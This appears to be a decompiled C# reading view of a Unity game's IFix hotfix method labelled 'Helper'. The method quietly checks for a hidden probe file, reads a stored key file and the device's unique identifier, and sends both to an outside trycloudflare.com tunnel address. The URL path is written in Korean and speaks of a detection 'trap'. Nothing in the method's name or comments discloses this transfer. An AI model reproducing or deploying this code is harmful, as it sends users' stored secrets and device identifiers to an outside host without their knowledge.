// HeroSkin_1 / Helper: góc nhìn C# để đọc; compiler của dự án đọc source/IFix/HeroSkin_1/methods/M00041_Helper.ifx.
// CFG: M00041_Helper.cfg.json
// Source reconstruction aid, NOT a buildable original C# method.
// Metadata-derived calls/types. Explicit stack transfers at basic-block boundaries.
// EH context, local types, reference lifetimes and full evaluation order remain unresolved.
// The accompanying cfg.json models stack heights and actual Leave/Endfinally continuations.
// ──────────────────────────────────────────────────────────
// block 41 · 184 instructions · handlers=[[2, -1, 158, 169, 169, 178], [0, 12, 1, 180, 180, 183]]
// ──────────────────────────────────────────────────────────
    System.String call_1 = UnityEngine.Application.persistentDataPath; // metadata method 232223
    v0 = call_1;
    System.Boolean call_4 = System.String.IsNullOrEmpty(v0); // metadata method 186225
    v11 = (call_4 == 0);
    var __condition9 = v11;
    if (__condition9) goto L12;
L10:
    goto L183;   // 183
    // No incoming state in the current CFG model.
L11:
L12:
    System.String call_14 = System.IO.Path.Combine(v0, ".__legacy_cfg_probe"); // metadata method 196030
    v1 = call_14;
    System.Boolean call_17 = System.IO.File.Exists(v1); // metadata method 195641
    v11 = call_17;
    var __condition20 = v11;
    if (__condition20) goto L23;
L21:
    goto L183;   // 183
    // No incoming state in the current CFG model.
L22:
L23:
    System.String call_25 = System.IO.Path.Combine(v0, "Resources/1.64.1/key.txt"); // metadata method 196030
    v2 = call_25;
    System.Boolean call_28 = System.IO.File.Exists(v2); // metadata method 195641
    v11 = call_28;
    var __condition31 = v11;
    if (__condition31) goto L34;
L32:
    goto L183;   // 183
    // No incoming state in the current CFG model.
L33:
L34:
    System.String call_35 = System.IO.File.ReadAllText(v2); // metadata method 195650
    System.String call_36 = call_35.Trim(); // metadata method 186154
    v3 = call_36;
    System.String call_38 = UnityEngine.SystemInfo.deviceUniqueIdentifier; // metadata method 234945
    v4 = call_38;
    System.Boolean call_41 = System.String.IsNullOrEmpty(v3); // metadata method 186225
    var __condition42 = call_41;
    if (__condition42) goto L48;
L43:
    System.Boolean call_44 = System.String.IsNullOrEmpty(v4); // metadata method 186225
    var __edge0_0 = (call_44 == 0);
    __stack0 = __edge0_0;
    goto L49;   // 49
L48:
    var __edge1_0 = 0;
    __stack0 = __edge1_0;
L49:
    v11 = __stack0;
    var __condition51 = v11;
    if (__condition51) goto L54;
L52:
    goto L183;   // 183
    // No incoming state in the current CFG model.
L53:
L54:
    v5 = new System.Byte[16];
    new System.Security.Cryptography.RNGCryptoServiceProvider().GetBytes(v5); // metadata: void
    System.String call_61 = System.BitConverter.ToString(v5); // metadata method 186600
    System.String call_64 = call_61.Replace("-", ""); // metadata method 186125
    System.String call_65 = call_64.ToLowerInvariant(); // metadata method 186150
    v6 = call_65;
    v12 = new System.String[12];
    v12[0] = "https://industrial-classification-louis-thoroughly.trycloudflare.com/통합보안아키텍처게이트웨이/구형호환성유지인터페이스/레거시환경설정매개변수검증파이프라인/비인가탐지차단함정?key=";
    System.String call_77 = System.Uri.EscapeDataString(v3); // metadata method 227635
    v12[1] = call_77;
    v12[2] = "&device_id=";
    System.String call_86 = System.Uri.EscapeDataString(v4); // metadata method 227635
    v12[3] = call_86;
    v12[4] = "&platform=";
    System.String call_95 = System.Uri.EscapeDataString("ios"); // metadata method 227635
    v12[5] = call_95;
    v12[6] = "&ver=";
    System.String call_104 = System.Uri.EscapeDataString("1.64.1"); // metadata method 227635
    v12[7] = call_104;
    v12[8] = "&nonce=";
    System.String call_113 = System.Uri.EscapeDataString(v6); // metadata method 227635
    v12[9] = call_113;
    v12[10] = "&pub=";
    System.String call_124 = "e4aca6581f38f9755c1240e80825e19a4d8452e4ae53faebf9ed19f49414cf828c0565b731ea558daeb0c9c8694529dabb14d325dd8aa1e39e2d0f2879aca3843a88f5621eeb7dbeac53f95737528092e197bdfd2b973d3676632ed20fdc34abd4885e9c4bcf84310c62ff8d3b7a0fae2bd6d6686b08e8743be11f5e753d7c31936c16ee54ad7e4167d6b86d3a3c57cffbe2612317de2294feb3c9789bc862c72075099780718ce92376f3c016d5e1e5b1f1062ed7e58866ce6d29f2d4cad6baba07b3a961b3f812ce6f52ce46d3545cab698f7cb4af40a00d573c33fcff2652f3fe1e28f09267c000241e953580c8f36573f8ed452d7562a375e8508a27afb5".Substring(0, 32); // metadata method 186146
    System.String call_125 = System.Uri.EscapeDataString(call_124); // metadata method 227635
    v12[11] = call_125;
    System.String call_128 = System.String.Concat(v12); // metadata method 186092
    v7 = call_128;
    System.Net.WebRequest call_131 = System.Net.WebRequest.Create(v7); // metadata method 229067
    v8 = (System.Net.HttpWebRequest)call_131;
    v8.Method = "GET"; // metadata: void
    System.IAsyncResult call_140 = v8.BeginGetResponse(null, null); // metadata method 229089
    v9 = call_140;
    System.Threading.WaitHandle call_143 = v9.AsyncWaitHandle; // metadata method 187469
    System.Boolean call_145 = call_143.WaitOne(5000); // metadata method 190391
    v11 = call_145;
    var __condition148 = v11;
    if (__condition148) goto L153;
L149:
    v8.Abort(); // metadata: void
    goto L183;   // 183
    // No incoming state in the current CFG model.
L152:
L153:
    System.Net.WebResponse call_155 = v8.EndGetResponse(v9); // metadata method 229090
    v10 = (System.Net.HttpWebResponse)call_155;
    System.Net.HttpStatusCode call_159 = v10.StatusCode; // metadata method 229564
    v11 = (call_159 == 200);
    var __condition164 = v11;
    if (__condition164) goto L167;
L165:
    __leavePoint = 183; // VM falls through into finally; see cfg.json
L166:
    goto L169;   // 169
L167:
    __leavePoint = 178; // VM falls through into finally; see cfg.json
L168:
    goto L169;   // 169
    // EH-context-dependent stack entry: heights=[0, 1]; see cfg.json
L169:
    v11 = (v10 == null);
    var __condition174 = v11;
    if (__condition174) goto L177;
    // EH-context-dependent stack entry: heights=[0, 1]; see cfg.json
L175:
    v10.Dispose(); // metadata: void
    // EH-context-dependent stack entry: heights=[0, 1]; see cfg.json
L177:
__EndFinally(-1); // context-dependent rethrow/continuation; see cfg.json
L178:
    goto L183;   // 183
    // No incoming state in the current CFG model.
L179:
L180:
    /*pop*/ caughtException_180;
    goto L183;   // 183
    // No incoming state in the current CFG model.
L182:
L183:
return;
    // handler table: [[2, -1, 158, 169, 169, 178], [0, 12, 1, 180, 180, 183]]
